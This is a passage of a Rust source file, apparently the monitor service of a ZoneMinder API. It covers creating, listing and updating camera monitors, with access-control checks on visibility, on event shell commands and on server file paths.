#![allow(clippy::result_large_err)]
use crate::dto::request::{
    AlarmControlRequest, CreateMonitorRequest, MonitorStateRequest, UpdateMonitorRequest,
};
use crate::dto::response::{CaptureEngine, MonitorResponse};
use crate::dto::{PaginatedResponse, PaginationParams};
use crate::entity::sea_orm_active_enums::MonitorType;
use crate::entity::{monitors, zones};
use crate::error::{AppError, AppResult, Resource, ResourceType};
use crate::repo;
use crate::server::state::AppState;
use crate::service::monitor_acl::MonitorScope;
use crate::util::authz::Level;
use once_cell::sync::Lazy;
use regex::Regex;
use rust_decimal::prelude::*;
use sea_orm::ActiveValue::{NotSet, Set};
use sea_orm::{
    ActiveModelTrait, ColumnTrait, EntityTrait, IntoActiveModel, QueryFilter, TransactionTrait,
};
use tracing::info;

fn monitor_not_found(id: u32) -> AppError {
    AppError::NotFoundError(Resource {
        details: vec![("id".to_string(), id.to_string())],
        resource_type: ResourceType::Monitor,
    })
}

/// Reject access to a monitor outside the caller's row-level ACL scope.
///
/// A monitor the caller can't see is `NotFoundError` (404), so its existence
/// isn't revealed. One they can see but not change at `required` is
/// `PermissionDeniedError` (403): GET already shows it exists.
fn ensure_visible(scope: &MonitorScope, id: u32, required: Level) -> AppResult<()> {
    if scope.allows(id, required) {
        Ok(())
    } else if scope.allows(id, Level::View) {
        Err(AppError::PermissionDeniedError(format!(
            "Edit access to monitor {id} required"
        )))
    } else {
        Err(monitor_not_found(id))
    }
}

/// Which engine captures each monitor, read once for a whole response.
struct Engines<'a> {
    state: &'a AppState,
    /// The monitors switched to zm-next.
    switched: std::collections::HashSet<u32>,
    available: bool,
}

impl<'a> Engines<'a> {
    async fn load(state: &'a AppState) -> Self {
        // Without zm-next here or on a peer there is nothing to look up.
        let switched = if state.config.zmnext.enabled || state.cluster.relays() {
            repo::zmnext_monitor::enabled_ids(state.db())
                .await
                .unwrap_or_else(|e| {
                    // As `is_enabled` does: a monitor falls back to zmc.
                    tracing::debug!("listing the zm-next monitors failed: {e}");
                    Vec::new()
                })
        } else {
            Vec::new()
        };
        Self {
            state,
            switched: switched.into_iter().collect(),
            available: crate::service::monitor_pipeline::available(state).is_ok(),
        }
    }

    fn mark(&self, mut monitor: MonitorResponse) -> MonitorResponse {
        let cluster = &self.state.cluster;
        let here = !cluster.relays()
            || crate::cluster::owner(cluster.this_server(), monitor.server_id)
                == crate::cluster::Owner::Here;
        // The switch outlives a hand-back to ZoneMinder's own daemons, which
        // start zmc whatever it says. Another server's side can't be read here.
        let runs_zmnext = self.state.config.zmnext.enabled && self.state.daemon_manager.is_some();
        let zmnext = self.switched.contains(&monitor.id) && (!here || runs_zmnext);
        monitor.capture_engine = Some(if zmnext {
            CaptureEngine::ZmNext
        } else {
            CaptureEngine::Zmc
        });
        monitor.zmnext_available = here.then_some(self.available);
        monitor
    }
}

pub async fn list_all(state: &AppState, scope: &MonitorScope) -> AppResult<Vec<MonitorResponse>> {
    tracing::debug!("Listing all monitors.");
    let filter = scope.visible_ids(Level::View);
    let monitors = repo::monitors::find_all(state.db(), filter.as_deref()).await?;
    let engines = Engines::load(state).await;
    Ok(monitors
        .into_iter()
        .map(|m| engines.mark(MonitorResponse::from(m).for_scope(scope)))
        .collect())
}

pub async fn list_paginated(
    state: &AppState,
    params: &PaginationParams,
    include_deleted: bool,
    scope: &MonitorScope,
) -> AppResult<PaginatedResponse<MonitorResponse>> {
    tracing::debug!("Listing monitors with pagination.");
    let filter = scope.visible_ids(Level::View);
    let (items, total) =
        repo::monitors::find_paginated(state.db(), params, filter.as_deref(), include_deleted)
            .await?;
    let engines = Engines::load(state).await;
    let responses: Vec<MonitorResponse> = items
        .into_iter()
        .map(|m| engines.mark(MonitorResponse::from(m).for_scope(scope)))
        .collect();
    Ok(PaginatedResponse::from_params(responses, total, params))
}

pub async fn get_by_id(
    state: &AppState,
    id: u32,
    scope: &MonitorScope,
) -> AppResult<MonitorResponse> {
    tracing::debug!("Getting monitor by ID: {id}.");
    ensure_visible(scope, id, Level::View)?;
    let monitor = repo::monitors::find_by_id(state.db(), id)
        .await?
        .ok_or_else(|| monitor_not_found(id))?;
    Ok(MonitorResponse::from(monitor).for_scope(scope))
}

/// [`get_by_id`], with the engine that captures the monitor: what
/// `GET /monitors/{id}` answers. The many internal callers don't need it.
pub async fn view(state: &AppState, id: u32, scope: &MonitorScope) -> AppResult<MonitorResponse> {
    let monitor = get_by_id(state, id, scope).await?;
    Ok(Engines::load(state).await.mark(monitor))
}

/// The "All" zone ZoneMinder gives every new monitor: the whole picture,
/// with the thresholds of ZoneMinder's "Default" zone preset. Since 1.39.3
/// thresholds are a percentage of the zone, so this suits any resolution
/// and orientation.
fn default_zone(monitor_id: u32) -> zones::ActiveModel {
    use crate::entity::sea_orm_active_enums::{CheckMethod, Units, ZoneType};
    let pct = |v: i64, scale: u32| Some(Decimal::new(v, scale));
    zones::ActiveModel {
        monitor_id: Set(monitor_id),
        name: Set("All".to_string()),
        r#type: Set(ZoneType::Active),
        units: Set(Units::Percent),
        num_coords: Set(4),
        coords: Set("0.00,0.00 100.00,0.00 100.00,100.00 0.00,100.00".to_string()),
        area: Set(10000),
        check_method: Set(CheckMethod::Blobs),
        min_pixel_threshold: Set(Some(25)),
        min_alarm_pixels: Set(pct(5, 1)),
        max_alarm_pixels: Set(pct(75, 0)),
        filter_x: Set(Some(3)),
        filter_y: Set(Some(3)),
        min_filter_pixels: Set(pct(35, 2)),
        max_filter_pixels: Set(pct(75, 0)),
        min_blob_pixels: Set(pct(3, 1)),
        min_blobs: Set(Some(1)),
        ..Default::default()
    }
}

/// Turn the monitor's zones with its picture when Orientation changes.
/// See [`crate::service::zone_orientation`].
async fn reorient_zones<C: sea_orm::ConnectionTrait>(
    conn: &C,
    before: &monitors::Model,
    after: &monitors::Model,
) -> AppResult<()> {
    if before.orientation == after.orientation {
        return Ok(());
    }
    let (width, height) = repo::monitors::capture_size(after);
    let zs = zones::Entity::find()
        .filter(zones::Column::MonitorId.eq(after.id))
        .all(conn)
        .await?;
    for z in zs {
        let Some(coords) = crate::service::zone_orientation::reorient(
            &z.coords,
            &before.orientation,
            &after.orientation,
            width,
            height,
        ) else {
            continue;
        };
        let mut am: zones::ActiveModel = z.into();
        am.coords = Set(coords);
        am.update(conn).await?;
    }
    Ok(())
}

/// 0 means that zmc takes the size from the camera, which it does for an
/// `Ffmpeg` monitor only, from ZoneMinder 1.39.63.
fn check_size(kind: &MonitorType, width: Option<u16>, height: Option<u16>) -> AppResult<()> {
    if width != Some(0) && height != Some(0) {
        return Ok(());
    }
    if *kind != MonitorType::Ffmpeg {
        return Err(AppError::BadRequestError(
            "width and height must be at least 1. Only an Ffmpeg monitor takes its size from the \
             camera"
                .to_string(),
        ));
    }
    crate::util::zm_schema::require_camera_size().map_err(AppError::BadRequestError)
}

/// The monitor ids a `LinkedMonitors` expression names, or why zmc couldn't
/// read it. zmc splits the value on `| & ( ) ,` and reads each piece as
/// `<monitor id>` or `<monitor id>:<zone id>`.
pub fn linked_monitor_ids(expr: &str) -> Result<Vec<u32>, String> {
    let id = |digits: &str| -> Option<u32> {
        if digits.is_empty() || !digits.bytes().all(|b| b.is_ascii_digit()) {
            return None;
        }
        digits.parse().ok()
    };
    let mut ids = Vec::new();
    for token in expr.split(['|', '&', '(', ')', ',']) {
        let token = token.trim();
        if token.is_empty() {
            continue;
        }
        let (monitor, zone) = match token.split_once(':') {
            Some((m, z)) => (m, Some(z)),
            None => (token, None),
        };
        let monitor_id = id(monitor);
        if monitor_id.is_none() || zone.is_some_and(|z| id(z).is_none()) {
            return Err(format!(
                "linked_monitors: '{token}' is not a monitor id or monitor id:zone id"
            ));
        }
        ids.extend(monitor_id);
    }
    Ok(ids)
}

/// `linked_monitors` must parse, and name only monitors the caller can see.
/// A hidden monitor gets the same answer as one that doesn't exist.
fn check_linked_monitors(expr: Option<&str>, scope: &MonitorScope) -> AppResult<()> {
    let Some(expr) = expr else {
        return Ok(());
    };
    let ids = linked_monitor_ids(expr).map_err(AppError::BadRequestError)?;
    if let Some(id) = ids.into_iter().find(|&id| !scope.allows(id, Level::View)) {
        return Err(AppError::BadRequestError(format!(
            "linked_monitors: monitor {id} not found"
        )));
    }
    Ok(())
}

pub async fn create(state: &AppState, req: CreateMonitorRequest) -> AppResult<MonitorResponse> {
    // Name only: the request carries camera RTSP/ONVIF credentials.
    info!("Creating new monitor: {}.", req.name);
    // Creating needs unrestricted access, so every monitor is visible.
    check_linked_monitors(req.linked_monitors.as_deref(), &MonitorScope::All)?;
    check_size(&req.r#type, req.width, req.height)?;

    // Convert string values to their corresponding enum types
    let monitor_type = req.r#type.clone();
    let function = req.function.clone();
    let capturing = req.capturing.clone();
    let decoding = req.decoding.clone();
    let rtsp2_web_type = req.rtsp2_web_type.clone();
    let orientation = req.orientation.clone();
    let recording_source = req.recording_source.clone();
    let default_codec = req.default_codec.clone();
    let importance = req.importance.clone();
    let analysing = req.analysing.clone();
    let analysis_source = req.analysis_source.clone();
    let analysis_image = req.analysis_image.clone();
    let recording = req.recording.clone();

    // Create a new ActiveModel for the monitor
    let monitor = monitors::ActiveModel {
        id: Set(0), // This will be auto-generated
        name: Set(req.name),
        deleted: req.deleted.map_or(NotSet, |v| Set(v as i8)),
        notes: Set(req.notes),
        server_id: Set(req.server_id),
        storage_id: req.storage_id.map_or(NotSet, |v| Set(Some(v))),
        manufacturer_id: Set(req.manufacturer_id),
        model_id: Set(req.model_id),
        r#type: Set(monitor_type),
        function: function.map_or(NotSet, Set),
        capturing: capturing.map_or(NotSet, Set),
        enabled: req.enabled.map(Set).unwrap_or(NotSet),
        decoding_enabled: req.decoding_enabled.map_or(NotSet, Set),
        decoding: decoding.map_or(NotSet, Set),
        rtsp2_web_enabled: req.rtsp2_web_enabled.map_or(NotSet, Set),
        rtsp2_web_type: rtsp2_web_type.map_or(NotSet, Set),
        janus_enabled: req.janus_enabled.map_or(NotSet, Set),
        janus_audio_enabled: req.janus_audio_enabled.map_or(NotSet, Set),
        janus_profile_override: Set(req.janus_profile_override.unwrap_or_default()),
        restream: req.restream.map_or(NotSet, Set),
        rtsp_user: Set(req.rtsp_user),
        janus_rtsp_session_timeout: Set(req.janus_rtsp_session_timeout.unwrap_or(0)),
        linked_monitors: Set(req.linked_monitors),
        triggers: req.triggers.map_or(NotSet, Set),
        event_start_command: req.event_start_command.map_or(NotSet, Set),
        event_end_command: req.event_end_command.map_or(NotSet, Set),
        onvif_url: req.onvif_url.map_or(NotSet, Set),
        onvif_events_path: req.onvif_events_path.map_or(NotSet, Set),
        onvif_username: req.onvif_username.map_or(NotSet, Set),
        onvif_password: req.onvif_password.map_or(NotSet, Set),
        onvif_options: req.onvif_options.map_or(NotSet, Set),
        onvif_event_listener: req.onvif_event_listener.map_or(NotSet, Set),
        onvif_event_tags: req.onvif_event_tags.map_or(NotSet, Set),
        onvif_alarm_text: Set(req.onvif_alarm_text),
        use_amcrest_api: req.use_amcrest_api.map_or(NotSet, Set),
        // Always sent. The schema declares `Device tinytext NOT NULL default ''`,
        // and MySQL drops a literal default on a TEXT column when it creates
        // the table, so the column has none. MySQL 9.7 in strict mode then
        // refuses an insert that leaves it out.
        device: Set(req.device.unwrap_or_default()),
        channel: req.channel.map_or(NotSet, Set),
        format: req.format.map_or(NotSet, Set),
        v4l_multi_buffer: Set(req.v4l_multi_buffer),
        v4l_captures_per_frame: Set(req.v4l_captures_per_frame),
        protocol: Set(req.protocol),
        method: Set(req.method),
        host: Set(req.host),
        port: req.port.map_or(NotSet, Set),
        sub_path: req.sub_path.map_or(NotSet, Set),
        path: Set(req.path),
        second_path: Set(req.second_path),
        options: Set(req.options),
        user: Set(req.user),
        pass: Set(req.pass),
        width: req.width.map_or(NotSet, Set),
        height: req.height.map_or(NotSet, Set),
        // zmc writes these, and no client may.
        last_width: NotSet,
        last_height: NotSet,
        colours: req.colours.map_or(NotSet, Set),
        palette: req.palette.map_or(NotSet, Set),
        orientation: orientation.map_or(NotSet, Set),
        deinterlacing: req.deinterlacing.map_or(NotSet, Set),
        decoder: Set(req.decoder),
        decoder_hw_accel_name: Set(req.decoder_hw_accel_name),
        decoder_hw_accel_device: Set(req.decoder_hw_accel_device),
        save_jpe_gs: req.save_jpe_gs.map_or(NotSet, Set),
        video_writer: req.video_writer.map_or(NotSet, Set),
        output_codec: Set(req.output_codec.unwrap_or(0)),
        encoder: Set(req.encoder),
        output_container: Set(req.output_container),
        encoder_parameters: Set(req.encoder_parameters),
        record_audio: req.record_audio.map_or(NotSet, Set),
        recording_source: recording_source.map_or(NotSet, Set),
        brightness: req.brightness.map_or(NotSet, |v| Set(Some(v))),
        contrast: req.contrast.map_or(NotSet, |v| Set(Some(v))),
        hue: req.hue.map_or(NotSet, |v| Set(Some(v))),
        colour: req.colour.map_or(NotSet, |v| Set(Some(v))),
        event_prefix: req.event_prefix.map_or(NotSet, Set),
        label_format: Set(req.label_format),
        label_x: req.label_x.map_or(NotSet, Set),
        label_y: req.label_y.map_or(NotSet, Set),
        label_size: req.label_size.map_or(NotSet, Set),
        image_buffer_count: req.image_buffer_count.map_or(NotSet, Set),
        max_image_buffer_count: req.max_image_buffer_count.map_or(NotSet, Set),
        warmup_count: req.warmup_count.map_or(NotSet, Set),
        pre_event_count: req.pre_event_count.map_or(NotSet, Set),
        post_event_count: req.post_event_count.map_or(NotSet, Set),
        stream_replay_buffer: req.stream_replay_buffer.map_or(NotSet, Set),
        alarm_frame_count: req.alarm_frame_count.map_or(NotSet, Set),
        section_length: req.section_length.map_or(NotSet, Set),
        section_length_warn: req.section_length_warn.map_or(NotSet, Set),
        event_close_mode: req.event_close_mode.map_or(NotSet, Set),
        min_section_length: req.min_section_length.map_or(NotSet, Set),
        motion_frame_skip: req.motion_frame_skip.map_or(NotSet, Set),
        device_class: req.device_class.clone().map(Set).unwrap_or(NotSet),
        audio_detection: req.audio_detection.map(Set).unwrap_or(NotSet),
        audio_threshold: req.audio_threshold.map(Set).unwrap_or(NotSet),
        audio_alarm_score: req.audio_alarm_score.map(Set).unwrap_or(NotSet),
        analysis_fps_limit: Set(req
            .analysis_fps_limit
            .map(|f| Decimal::from_f64(f).unwrap_or_default())),
        analysis_update_delay: req.analysis_update_delay.map_or(NotSet, Set),
        max_fps: Set(req
            .max_fps
            .map(|f| Decimal::from_f64(f).unwrap_or_default())),
        alarm_max_fps: Set(req
            .alarm_max_fps
            .map(|f| Decimal::from_f64(f).unwrap_or_default())),
        fps_report_interval: req.fps_report_interval.map_or(NotSet, Set),
        ref_blend_perc: req.ref_blend_perc.map_or(NotSet, Set),
        alarm_ref_blend_perc: req.alarm_ref_blend_perc.map_or(NotSet, Set),
        controllable: req.controllable.map_or(NotSet, Set),
        control_id: Set(req.control_id),
        control_device: Set(req.control_device),
        control_address: Set(req.control_address),
        auto_stop_timeout: Set(req
            .auto_stop_timeout
            .map(|f| Decimal::from_f64(f).unwrap_or_default())),
        track_motion: req.track_motion.map_or(NotSet, Set),
        track_delay: Set(req.track_delay),
        return_location: req.return_location.map_or(NotSet, Set),
        return_delay: Set(req.return_delay),
        modect_during_ptz: req.modect_during_ptz.map_or(NotSet, Set),
        default_rate: req.default_rate.map_or(NotSet, Set),
        default_scale: req.default_scale.map_or(NotSet, Set),
        default_codec: default_codec.map_or(NotSet, Set),
        signal_check_points: req.signal_check_points.map_or(NotSet, Set),
        signal_check_colour: req.signal_check_colour.map_or(NotSet, Set),
        web_colour: req.web_colour.map_or(NotSet, Set),
        exif: req.exif.map_or(NotSet, Set),
        sequence: Set(req.sequence),
        zone_count: req.zone_count.map_or(NotSet, Set),
        refresh: Set(req.refresh),
        latitude: Set(req
            .latitude
            .map(|f| Decimal::from_f64(f).unwrap_or_default())),
        longitude: Set(req
            .longitude
            .map(|f| Decimal::from_f64(f).unwrap_or_default())),
        rtsp_server: req.rtsp_server.map_or(NotSet, Set),
        rtsp_stream_name: req.rtsp_stream_name.map_or(NotSet, Set),
        soap_wsa_compl: req.soap_wsa_compl.map_or(NotSet, Set),
        importance: importance.map_or(NotSet, Set),
        mqtt_enabled: req.mqtt_enabled.map_or(NotSet, Set),
        mqtt_subscriptions: req.mqtt_subscriptions.map_or(NotSet, |v| Set(Some(v))),
        startup_delay: req.startup_delay.map_or(NotSet, Set),
        analysing: analysing.map_or(NotSet, Set),
        analysis_source: analysis_source.map_or(NotSet, Set),
        analysis_image: analysis_image.map_or(NotSet, Set),
        analysis_image_opacity: req.analysis_image_opacity.map_or(NotSet, Set),
        object_detection: req.object_detection.map_or(NotSet, Set),
        object_detection_model: req.object_detection_model.map_or(NotSet, Set),
        object_detection_object_threshold: req
            .object_detection_object_threshold
            .map_or(NotSet, Set),
        object_detection_nms_threshold: req.object_detection_nms_threshold.map_or(NotSet, Set),
        what_display: req.what_display.map_or(NotSet, Set),
        recording: recording.map_or(NotSet, Set),
        default_player: req.default_player.map_or(NotSet, |v| Set(Some(v))),
        stream_channel: req.stream_channel.map_or(NotSet, Set),
        go2_rtc_enabled: req.go2rtc_enabled.map_or(NotSet, Set),
        go2_rtc_disable_back_channel: req.go2rtc_disable_back_channel.map_or(NotSet, Set),
        cpu_affinity: req.cpu_affinity.map_or(NotSet, Set),
        // Not on the request DTO; the DB default applies.
        output_codec_name: NotSet,
        encoder_hw_accel_name: req.encoder_hw_accel_name.map_or(NotSet, |v| Set(Some(v))),
        encoder_hw_accel_device: req.encoder_hw_accel_device.map_or(NotSet, |v| Set(Some(v))),
        wall_clock_timestamps: req.wall_clock_timestamps.map_or(NotSet, Set),
    };

    // The monitor and its full-frame zone go in together, as ZoneMinder's
    // monitor editor adds them: without a zone, Modect never alarms.
    let txn = state.db().begin().await?;
    let result = repo::monitors::create(&txn, monitor).await?;
    default_zone(result.id).insert(&txn).await?;
    txn.commit().await?;
    crate::service::monitor_daemons::created(state, &result).await;

    Ok(Engines::load(state)
        .await
        .mark(MonitorResponse::from(result)))
}

/// `EventStartCommand`/`EventEndCommand` are run by `zmc` (through `/bin/sh -c`
/// when they hold a `%` tag), so changing one is shell access on the server.
/// ZoneMinder keeps that to System editors. Sending the
/// current value again is not a change.
pub fn ensure_may_set_event_commands(
    perms: &crate::util::authz::UserPermissions,
    requested: [Option<&str>; 2],
    current: [&str; 2],
) -> AppResult<()> {
    if perms.system >= Level::Edit {
        return Ok(());
    }
    let changed = requested
        .iter()
        .zip(current)
        .any(|(req, cur)| req.is_some_and(|r| r != cur));
    if changed {
        return Err(AppError::PermissionDeniedError(
            "changing a monitor's event commands needs System Edit".to_string(),
        ));
    }
    Ok(())
}

/// Whether a monitor of this type opens `path` as a file on this server. A
/// `Remote` monitor's path is a path on the camera.
fn reads_a_file(kind: &MonitorType, path: Option<&str>) -> bool {
    *kind != MonitorType::Remote && path.is_some_and(|p| p.trim_start().starts_with('/'))
}

/// A monitor plays whatever file its path names, another monitor's recordings
/// included. So a caller who may not see every monitor can't point one at a
/// file. Saving a path that was already there is fine.
fn ensure_may_read_files(
    scope: &MonitorScope,
    before: &monitors::Model,
    req: &UpdateMonitorRequest,
) -> AppResult<()> {
    if !scope.is_restricted() {
        return Ok(());
    }
    let kind = req.r#type.as_ref().unwrap_or(&before.r#type);
    for (old, new) in [
        (&before.path, &req.path),
        (&before.second_path, &req.second_path),
    ] {
        let path = new.as_ref().or(old.as_ref()).map(String::as_str);
        let unchanged = old.as_deref() == path && reads_a_file(&before.r#type, path);
        if reads_a_file(kind, path) && !unchanged {
            return Err(AppError::PermissionDeniedError(
                "only a user with access to every monitor may point one at a file on the server"
                    .to_string(),
            ));
        }
    }
    Ok(())
}

pub async fn update(
    state: &AppState,
    id: u32,
    req: UpdateMonitorRequest,
    scope: &MonitorScope,
    perms: &crate::util::authz::UserPermissions,
) -> AppResult<MonitorResponse> {
    // Id only: the request carries camera RTSP/ONVIF credentials.
    info!("Updating monitor with ID: {id}.");
    ensure_visible(scope, id, Level::Edit)?;
    check_linked_monitors(req.linked_monitors.as_deref(), scope)?;

    // Fetch the monitor through the repository
    let monitor_model = repo::monitors::find_by_id(state.db(), id)
        .await?
        .ok_or_else(|| {
            AppError::NotFoundError(Resource {
                details: vec![("id".to_string(), id.to_string())],
                resource_type: ResourceType::File,
            })
        })?;
    ensure_may_set_event_commands(
        perms,
        [
            req.event_start_command.as_deref(),
            req.event_end_command.as_deref(),
        ],
        [
            &monitor_model.event_start_command,
            &monitor_model.event_end_command,
        ],
    )?;

    ensure_may_read_files(scope, &monitor_model, &req)?;

    // Another type can't do without the size an Ffmpeg monitor may not have.
    let kind = req.r#type.as_ref().unwrap_or(&monitor_model.r#type);
    let leaves_ffmpeg = monitor_model.r#type == MonitorType::Ffmpeg && *kind != MonitorType::Ffmpeg;
    let stored = |v| leaves_ffmpeg.then_some(v);
    check_size(
        kind,
        req.width.or(stored(monitor_model.width)),
        req.height.or(stored(monitor_model.height)),
    )?;

    // The row as it was, to stop its daemons with after the save.
    let before = monitor_model.clone();
    let mut monitor: monitors::ActiveModel = monitor_model.into();

    // Update fields if they are provided in the request
    if let Some(name) = req.name {
        monitor.name = Set(name);
    }
    if let Some(deleted) = req.deleted {
        monitor.deleted = Set(deleted as i8);
    }
    if let Some(enabled) = req.enabled {
        monitor.enabled = Set(enabled);
    }
    if let Some(v) = req.go2rtc_enabled {
        monitor.go2_rtc_enabled = Set(v);
    }
    if let Some(v) = req.go2rtc_disable_back_channel {
        monitor.go2_rtc_disable_back_channel = Set(v);
    }
    if let Some(v) = req.cpu_affinity {
        monitor.cpu_affinity = Set(v);
    }
    if let Some(v) = req.wall_clock_timestamps {
        monitor.wall_clock_timestamps = Set(v);
    }
    if let Some(v) = req.default_player {
        monitor.default_player = Set(Some(v));
    }
    if let Some(v) = req.encoder_hw_accel_name {
        monitor.encoder_hw_accel_name = Set(Some(v));
    }
    if let Some(v) = req.encoder_hw_accel_device {
        monitor.encoder_hw_accel_device = Set(Some(v));
    }
    if let Some(v) = req.stream_channel {
        monitor.stream_channel = Set(v);
    }
    if let Some(v) = req.what_display {
        monitor.what_display = Set(v);
    }
    if let Some(v) = req.analysis_image_opacity {
        monitor.analysis_image_opacity = Set(v);
    }
    if let Some(v) = req.object_detection {
        monitor.object_detection = Set(v);
    }
    if let Some(v) = req.object_detection_model {
        monitor.object_detection_model = Set(v);
    }
    if let Some(v) = req.object_detection_object_threshold {
        monitor.object_detection_object_threshold = Set(v);
    }
    if let Some(v) = req.object_detection_nms_threshold {
        monitor.object_detection_nms_threshold = Set(v);
    }
    if req.notes.is_some() {
        monitor.notes = Set(req.notes);
    }
    if req.server_id.is_some() {
        monitor.server_id = Set(req.server_id);
    }
    if let Some(storage_id) = req.storage_id {
        monitor.storage_id = Set(Some(storage_id));
    }
    if req.manufacturer_id.is_some() {
        monitor.manufacturer_id = Set(req.manufacturer_id);
    }
    if req.model_id.is_some() {
        monitor.model_id = Set(req.model_id);
    }
    if let Some(monitor_type) = req.r#type {
        monitor.r#type = Set(monitor_type);
    }
    if let Some(function) = req.function {
        monitor.function = Set(function);
    }
    if let Some(capturing) = req.capturing {
        monitor.capturing = Set(capturing);
    }
    if let Some(decoding_enabled) = req.decoding_enabled {
        monitor.decoding_enabled = Set(decoding_enabled);
    }
    if let Some(decoding) = req.decoding {
        monitor.decoding = Set(decoding);
    }
    if let Some(rtsp2_web_enabled) = req.rtsp2_web_enabled {
        monitor.rtsp2_web_enabled = Set(rtsp2_web_enabled);
    }
    if let Some(rtsp2_web_type) = req.rtsp2_web_type {
        monitor.rtsp2_web_type = Set(rtsp2_web_type);
    }
    if let Some(janus_enabled) = req.janus_enabled {
        monitor.janus_enabled = Set(janus_enabled);
    }
    if let Some(janus_audio_enabled) = req.janus_audio_enabled {
        monitor.janus_audio_enabled = Set(janus_audio_enabled);
    }
    if let Some(janus_profile_override) = req.janus_profile_override {
        monitor.janus_profile_override = Set(janus_profile_override);
    }
    if let Some(restream) = req.restream {
        monitor.restream = Set(restream);
    }
    if req.rtsp_user.is_some() {
        monitor.rtsp_user = Set(req.rtsp_user);
    }
    if let Some(janus_rtsp_session_timeout) = req.janus_rtsp_session_timeout {
        monitor.janus_rtsp_session_timeout = Set(janus_rtsp_session_timeout);
    }
    if req.linked_monitors.is_some() {
        monitor.linked_monitors = Set(req.linked_monitors);
    }
    if let Some(triggers) = req.triggers {
        monitor.triggers = Set(triggers);
    }
    if let Some(event_start_command) = req.event_start_command {
        monitor.event_start_command = Set(event_start_command);
    }
    if let Some(event_end_command) = req.event_end_command {
        monitor.event_end_command = Set(event_end_command);
    }
    if let Some(onvif_url) = req.onvif_url {
        monitor.onvif_url = Set(onvif_url);
    }
    if let Some(onvif_events_path) = req.onvif_events_path {
        monitor.onvif_events_path = Set(onvif_events_path);
    }
    if let Some(onvif_username) = req.onvif_username {
        monitor.onvif_username = Set(onvif_username);
    }
    if let Some(onvif_password) = req.onvif_password {
        monitor.onvif_password = Set(onvif_password);
    }
    if let Some(onvif_options) = req.onvif_options {
        monitor.onvif_options = Set(onvif_options);
    }
    if let Some(onvif_event_listener) = req.onvif_event_listener {
        monitor.onvif_event_listener = Set(onvif_event_listener);
    }
    if let Some(v) = req.onvif_event_tags {
        monitor.onvif_event_tags = Set(v);
    }
    if req.onvif_alarm_text.is_some() {
        monitor.onvif_alarm_text = Set(req.onvif_alarm_text);
    }
    if let Some(use_amcrest_api) = req.use_amcrest_api {
        monitor.use_amcrest_api = Set(use_amcrest_api);
    }
    if let Some(device) = req.device {
        monitor.device = Set(device);
    }
    if let Some(channel) = req.channel {
        monitor.channel = Set(channel);
    }
    if let Some(format) = req.format {
        monitor.format = Set(format);
    }
    if req.v4l_multi_buffer.is_some() {
        monitor.v4l_multi_buffer = Set(req.v4l_multi_buffer);
    }
    if req.v4l_captures_per_frame.is_some() {
        monitor.v4l_captures_per_frame = Set(req.v4l_captures_per_frame);
    }
    if req.protocol.is_some() {
        monitor.protocol = Set(req.protocol);
    }
    if req.method.is_some() {
        monitor.method = Set(req.method);
    }
    if req.host.is_some() {
        monitor.host = Set(req.host);
    }
    if let Some(port) = req.port {
        monitor.port = Set(port);
    }
    if let Some(sub_path) = req.sub_path {
        monitor.sub_path = Set(sub_path);
    }
    if req.path.is_some() {
        monitor.path = Set(req.path);
    }
    if req.second_path.is_some() {
        monitor.second_path = Set(req.second_path);
    }
    if req.options.is_some() {
        monitor.options = Set(req.options);
    }
    if req.user.is_some() {
        monitor.user = Set(req.user);
    }
    if req.pass.is_some() {
        monitor.pass = Set(req.pass);
    }
    if let Some(width) = req.width {
        monitor.width = Set(width);
    }
    if let Some(height) = req.height {
        monitor.height = Set(height);
    }
    if let Some(colours) = req.colours {
        monitor.colours = Set(colours);
    }
    if let Some(palette) = req.palette {
        monitor.palette = Set(palette);
    }
    if let Some(orientation) = req.orientation {
        monitor.orientation = Set(orientation);
    }
    if let Some(deinterlacing) = req.deinterlacing {
        monitor.deinterlacing = Set(deinterlacing);
    }
    if req.decoder.is_some() {
        monitor.decoder = Set(req.decoder);
    }
    if req.decoder_hw_accel_name.is_some() {
        monitor.decoder_hw_accel_name = Set(req.decoder_hw_accel_name);
    }
    if req.decoder_hw_accel_device.is_some() {
        monitor.decoder_hw_accel_device = Set(req.decoder_hw_accel_device);
    }
    if let Some(save_jpe_gs) = req.save_jpe_gs {
        monitor.save_jpe_gs = Set(save_jpe_gs);
    }
    if let Some(video_writer) = req.video_writer {
        monitor.video_writer = Set(video_writer);
    }
    if let Some(output_codec) = req.output_codec {
        monitor.output_codec = Set(output_codec);
    }
    if req.encoder.is_some() {
        monitor.encoder = Set(req.encoder);
    }
    if let Some(output_container) = req.output_container {
        monitor.output_container = Set(Some(output_container));
    }
    if req.encoder_parameters.is_some() {
        monitor.encoder_parameters = Set(req.encoder_parameters);
    }
    if let Some(record_audio) = req.record_audio {
        monitor.record_audio = Set(record_audio);
    }
    if let Some(recording_source) = req.recording_source {
        monitor.recording_source = Set(recording_source);
    }
    if let Some(brightness) = req.brightness {
        monitor.brightness = Set(Some(brightness));
    }
    if let Some(contrast) = req.contrast {
        monitor.contrast = Set(Some(contrast));
    }
    if let Some(hue) = req.hue {
        monitor.hue = Set(Some(hue));
    }
    if let Some(colour) = req.colour {
        monitor.colour = Set(Some(colour));
    }
    if let Some(event_prefix) = req.event_prefix {
        monitor.event_prefix = Set(event_prefix);
    }
    if req.label_format.is_some() {
        monitor.label_format = Set(req.label_format);
    }
    if let Some(label_x) = req.label_x {
        monitor.label_x = Set(label_x);
    }
    if let Some(label_y) = req.label_y {
        monitor.label_y = Set(label_y);
    }
    if let Some(label_size) = req.label_size {
        monitor.label_size = Set(label_size);
    }
    if let Some(image_buffer_count) = req.image_buffer_count {
        monitor.image_buffer_count = Set(image_buffer_count);
    }
    if let Some(max_image_buffer_count) = req.max_image_buffer_count {
        monitor.max_image_buffer_count = Set(max_image_buffer_count);
    }
    if let Some(warmup_count) = req.warmup_count {
        monitor.warmup_count = Set(warmup_count);
    }
    if let Some(pre_event_count) = req.pre_event_count {
        monitor.pre_event_count = Set(pre_event_count);
    }
    if let Some(post_event_count) = req.post_event_count {
        monitor.post_event_count = Set(post_event_count);
    }
    if let Some(stream_replay_buffer) = req.stream_replay_buffer {
        monitor.stream_replay_buffer = Set(stream_replay_buffer);
    }
    if let Some(alarm_frame_count) = req.alarm_frame_count {
        monitor.alarm_frame_count = Set(alarm_frame_count);
    }
    if let Some(section_length) = req.section_length {
        monitor.section_length = Set(section_length);
    }
    if let Some(section_length_warn) = req.section_length_warn {
        monitor.section_length_warn = Set(section_length_warn);
    }
    if let Some(event_close_mode) = req.event_close_mode {
        monitor.event_close_mode = Set(event_close_mode);
    }
    if let Some(min_section_length) = req.min_section_length {
        monitor.min_section_length = Set(min_section_length);
    }
